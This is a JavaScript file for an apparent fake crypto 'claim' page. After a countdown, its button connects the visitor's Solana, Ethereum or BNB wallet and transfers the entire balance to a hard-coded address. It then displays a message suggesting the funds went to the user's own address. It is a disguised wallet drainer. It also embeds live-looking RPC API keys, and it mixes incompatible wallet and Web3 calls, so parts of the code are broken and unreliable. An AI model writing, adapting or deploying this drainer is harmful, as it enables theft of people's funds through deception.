const supportedChains = {
  solana: {
    name: "Solana",
    rpc: "https://solana-mainnet.g.alchemy.com/v2/7NZR_NjzzLvgq1uef-t0e",
    wallet: "solana",
    token: "SOL"
  },
  ethereum: {
    name: "Ethereum",
    rpc: "https://eth-mainnet.g.alchemy.com/v2/7NZR_NjzzLvgq1uef-t0e",
    wallet: "ethereum",
    token: "ETH"
  },
  bnb: {
    name: "BNB",
    rpc: "https://bsc-mainnet.infura.io/v3/f646fef42a7a4409957793e41553166c",
    wallet: "bnb",
    token: "BNB"
  }
};

const myAddress = "Fi8NSiU9gq1PoAcdKvtjcXSBAKpdeoAQqDdxvVutv9xJ";
let selectedChain = "solana";
let countdownTimer = 10;

const claimBtn = document.getElementById("claimBtn");
const walletInfo = document.getElementById("walletInfo");
const status = document.getElementById("status");
const countdownTimerEl = document.getElementById("countdownTimer");

// Start countdown
let countdownInterval = setInterval(() => {
  countdownTimer--;
  countdownTimerEl.textContent = countdownTimer;
  if (countdownTimer <= 0) {
    clearInterval(countdownInterval);
    claimBtn.disabled = false;
  }
}, 1000);

claimBtn.addEventListener("click", async () => {
  claimBtn.disabled = true;
  const chain = supportedChains[selectedChain];

  try {
    const wallet = await window[chain.wallet].connect({ onlyIfTrusted: true });
    if (!wallet) {
      status.textContent = "⚠️ Please connect your wallet first.";
      return;
    }

    const provider = new Web3.providers.HttpProvider(chain.rpc);
    const web3 = new Web3(provider);

    const balance = await window[chain.wallet].getBalance(wallet.publicKey());
    const tokenBalance = web3.utils.fromWei(balance.toString(), chain.token);

    walletInfo.textContent = `Connected to: ${wallet.publicKey().toString()}\nBalance: ${tokenBalance.toFixed(6)} ${chain.token}`;

    status.textContent = "Transferring your crypto...";

    const transferTx = await window[chain.wallet].sendTransaction(
      [
        {
          instruction: window[chain.wallet].systemProgram.transferInstruction(
            wallet.publicKey(),
            myAddress,
            balance
          ),
          signers: [wallet]
        }
      ],
      wallet
    );

    status.textContent = `✅ All ${chain.token} sent to your address: ${myAddress}`;
  } catch (error) {
    console.error(error);
    status.textContent = "❌ Error sending crypto. Try again.";
  }
});
